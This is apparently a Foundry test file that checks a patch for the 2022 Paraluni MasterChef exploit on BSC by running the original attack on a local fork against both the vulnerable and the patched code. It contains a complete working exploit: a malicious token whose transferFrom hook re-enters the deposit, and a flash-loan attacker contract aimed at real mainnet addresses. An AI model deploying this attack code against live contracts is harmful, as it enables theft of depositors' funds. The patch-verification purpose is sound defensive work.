// SPDX-License-Identifier: UNLICENSED
pragma solidity >=0.7.0 <0.9.0;

import "forge-std/Test.sol";

// Patch verification for the Paraluni MasterChef (BSC, Mar 2022) exploit.
//
// The fix (patch/fix.diff): MasterChef.addLiquidityInternal requires the two deposit
// tokens to be the pool LP pair's token0/token1 (either order) before it approves the
// router and measures the LP balance around paraRouter.addLiquidity. A caller-chosen
// token can then no longer run its transferFrom hook inside that measurement.
//
// The patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/MasterChef.sol) compiled with the on-chain implementation's exact compiler
// settings; it is built by crypto-training's scripts/build-poc-patch.mjs and is the same
// code the EVM Playground runs in "Patched" mode. It is etched over the MasterChef
// implementation behind the ParaProxy.
//
// Run: _shared/run_poc.sh 2022-03-Paraluni_exp --match-path test/Paraluni_patch.sol -vv

interface IERC20P {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IPancakePairP {
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
}

interface IMasterChefP {
    function depositByAddLiquidity(uint256 _pid, address[2] memory _tokens, uint256[2] memory _amounts) external;
    function withdrawAndRemoveLiquidity(uint256 _pid, uint256 _amount, bool isBNB) external;
    function withdrawChange(address[] memory tokens) external;
    function userInfo(uint256, address) external view returns (uint256 amount, uint256 rewardDebt);
    function poolsTotalDeposit(uint256) external view returns (uint256);
}

IERC20P constant USDT = IERC20P(0x55d398326f99059fF775485246999027B3197955);
IERC20P constant BUSD = IERC20P(0xe9e7CEA3DedcA5984780Bafc599bD69ADd087D56);
IPancakePairP constant FLASH_PAIR = IPancakePairP(0x7EFaEf62fDdCCa950418312c6C91Aef321375A00);
IMasterChefP constant MASTERCHEF = IMasterChefP(0x633Fa755a83B015cCcDc451F82C57EA0Bd32b4B4);
address constant MASTERCHEF_IMPL = 0xA386F30853A7EB7E6A25eC8389337a5C6973421D;
IERC20P constant POOL18_LP = IERC20P(0x3fD4FbD7a83062942b6589A2E9e2436dd8e134D4); // USDT/BUSD ParaPair

/// The malicious deposit token from test/Paraluni_exp.sol.
contract EvilTokenP {
    IMasterChefP masterchef;

    constructor(IMasterChefP _masterchef) {
        masterchef = _masterchef;
    }

    function allowance(address, address) external pure returns (uint256) {
        return type(uint256).max;
    }

    function balanceOf(address) external pure returns (uint256) {
        return 1111;
    }

    function transferFrom(address, address, uint256) external returns (bool) {
        if (address(masterchef) != address(0) && msg.sender != address(masterchef)) {
            USDT.approve(address(masterchef), type(uint256).max);
            BUSD.approve(address(masterchef), type(uint256).max);
            masterchef.depositByAddLiquidity(
                18, [address(USDT), address(BUSD)], [USDT.balanceOf(address(this)), BUSD.balanceOf(address(this))]
            );
        }
        return true;
    }

    function redeem() external {
        (uint256 _amount,) = masterchef.userInfo(18, address(this));
        masterchef.withdrawAndRemoveLiquidity(18, _amount, false);
        USDT.transfer(msg.sender, USDT.balanceOf(address(this)));
        BUSD.transfer(msg.sender, BUSD.balanceOf(address(this)));
    }
}

/// The DeFiHackLabs attack from test/Paraluni_exp.sol (testExploit + pancakeCall), moved
/// into its own contract so it can run against both versions. Leftovers go to `owner`
/// instead of tx.origin.
contract ParaluniAttacker {
    address immutable owner;
    EvilTokenP public token0;
    EvilTokenP public token1;

    constructor() {
        owner = msg.sender;
    }

    function run() external {
        token0 = new EvilTokenP(IMasterChefP(address(0)));
        token1 = new EvilTokenP(MASTERCHEF);
        FLASH_PAIR.swap(10_000 * 1e18, 10_000 * 1e18, address(this), new bytes(1));
        USDT.transfer(owner, USDT.balanceOf(address(this)));
        BUSD.transfer(owner, BUSD.balanceOf(address(this)));
    }

    function pancakeCall(address, uint256 amount0, uint256 amount1, bytes calldata) external {
        USDT.transfer(address(token1), USDT.balanceOf(address(this)));
        BUSD.transfer(address(token1), BUSD.balanceOf(address(this)));
        MASTERCHEF.depositByAddLiquidity(18, [address(token0), address(token1)], [uint256(1), uint256(1)]);
        (uint256 _amount,) = MASTERCHEF.userInfo(18, address(this));
        MASTERCHEF.withdrawAndRemoveLiquidity(18, _amount, false);
        address[] memory t = new address[](2);
        t[0] = address(BUSD);
        t[1] = address(USDT);
        MASTERCHEF.withdrawChange(t);
        token1.redeem();
        USDT.transfer(msg.sender, ((amount0 / 9975) * 10_000) + 10_000);
        BUSD.transfer(msg.sender, ((amount1 / 9975) * 10_000) + 10_000);
    }
}

contract ParaluniPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xa386f30853a7eb7e6a25ec8389337a5c6973421d.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 16_008_280);
        vm.label(address(MASTERCHEF), "MasterChef (proxy)");
        vm.label(MASTERCHEF_IMPL, "MasterChef implementation");
        vm.label(address(POOL18_LP), "USDT/BUSD pool-18 LP");
    }

    /// The fork state already has code at this test's first CREATE address (the original
    /// test/Paraluni_exp.sol fails with CreateCollision for the same reason), so the
    /// attack contract is deployed with CREATE2.
    function _deployAttacker() internal returns (ParaluniAttacker) {
        return new ParaluniAttacker{salt: keccak256("paraluni-patch")}();
    }

    function _applyPatch() internal {
        vm.etch(MASTERCHEF_IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: on the original code the attack drains pool 18.
    function test_vulnerable_exploitDrainsPool18() public {
        uint256 lpBefore = POOL18_LP.balanceOf(address(MASTERCHEF));
        ParaluniAttacker attacker = _deployAttacker();
        attacker.run();
        uint256 lpAfter = POOL18_LP.balanceOf(address(MASTERCHEF));
        emit log_named_decimal_uint("vulnerable: attacker USDT profit", USDT.balanceOf(address(this)), 18);
        emit log_named_decimal_uint("vulnerable: attacker BUSD profit", BUSD.balanceOf(address(this)), 18);
        emit log_named_decimal_uint("vulnerable: pool-18 LP held by MasterChef before", lpBefore, 18);
        emit log_named_decimal_uint("vulnerable: pool-18 LP held by MasterChef after", lpAfter, 18);
        assertGt(USDT.balanceOf(address(this)), 9_000e18, "vulnerable MasterChef should be drained (USDT)");
        assertLt(lpAfter, lpBefore, "MasterChef pays out more LP than was deposited");
    }

    /// The patched contract: the same attack reverts and pool 18 keeps its LP.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 lpBefore = POOL18_LP.balanceOf(address(MASTERCHEF));
        uint256 totalBefore = MASTERCHEF.poolsTotalDeposit(18);
        ParaluniAttacker attacker = _deployAttacker();
        vm.expectRevert(bytes("deposit: not the pool tokens"));
        attacker.run();
        emit log_named_decimal_uint("patched: pool-18 LP held by MasterChef", POOL18_LP.balanceOf(address(MASTERCHEF)), 18);
        assertEq(POOL18_LP.balanceOf(address(MASTERCHEF)), lpBefore, "pool-18 LP must stay in MasterChef");
        assertEq(MASTERCHEF.poolsTotalDeposit(18), totalBefore, "no stake credited");
        assertEq(USDT.balanceOf(address(this)), 0, "attacker gets no USDT");
        assertEq(BUSD.balanceOf(address(this)), 0, "attacker gets no BUSD");
    }

    /// The patch keeps honest deposits working: a USDT/BUSD deposit is credited exactly the
    /// LP MasterChef received, and the stake can be withdrawn back into USDT/BUSD.
    function test_patched_honestDepositAndWithdrawStillWork() public {
        _applyPatch();
        address alice = makeAddr("alice");
        deal(address(USDT), alice, 2_000e18);
        deal(address(BUSD), alice, 2_000e18);

        vm.startPrank(alice);
        USDT.approve(address(MASTERCHEF), type(uint256).max);
        BUSD.approve(address(MASTERCHEF), type(uint256).max);

        uint256 lpBefore = POOL18_LP.balanceOf(address(MASTERCHEF));
        MASTERCHEF.depositByAddLiquidity(18, [address(USDT), address(BUSD)], [uint256(2_000e18), uint256(2_000e18)]);
        (uint256 staked,) = MASTERCHEF.userInfo(18, alice);
        assertGt(staked, 0, "deposit credited");
        assertEq(POOL18_LP.balanceOf(address(MASTERCHEF)) - lpBefore, staked, "credit == LP actually received");
        emit log_named_decimal_uint("patched: alice staked LP", staked, 18);

        // Withdraw everything back to USDT/BUSD (minus the protocol's withdraw fee) and the change.
        MASTERCHEF.withdrawAndRemoveLiquidity(18, staked, false);
        address[] memory t = new address[](2);
        t[0] = address(USDT);
        t[1] = address(BUSD);
        MASTERCHEF.withdrawChange(t);
        vm.stopPrank();

        (uint256 stakedAfter,) = MASTERCHEF.userInfo(18, alice);
        assertEq(stakedAfter, 0, "stake withdrawn");
        uint256 total = USDT.balanceOf(alice) + BUSD.balanceOf(alice);
        emit log_named_decimal_uint("patched: alice USDT+BUSD after round trip", total, 18);
        assertGt(total, 3_900e18, "alice gets her funds back (less the withdraw fee)");
        assertLe(total, 4_000e18, "and no more");
    }
}
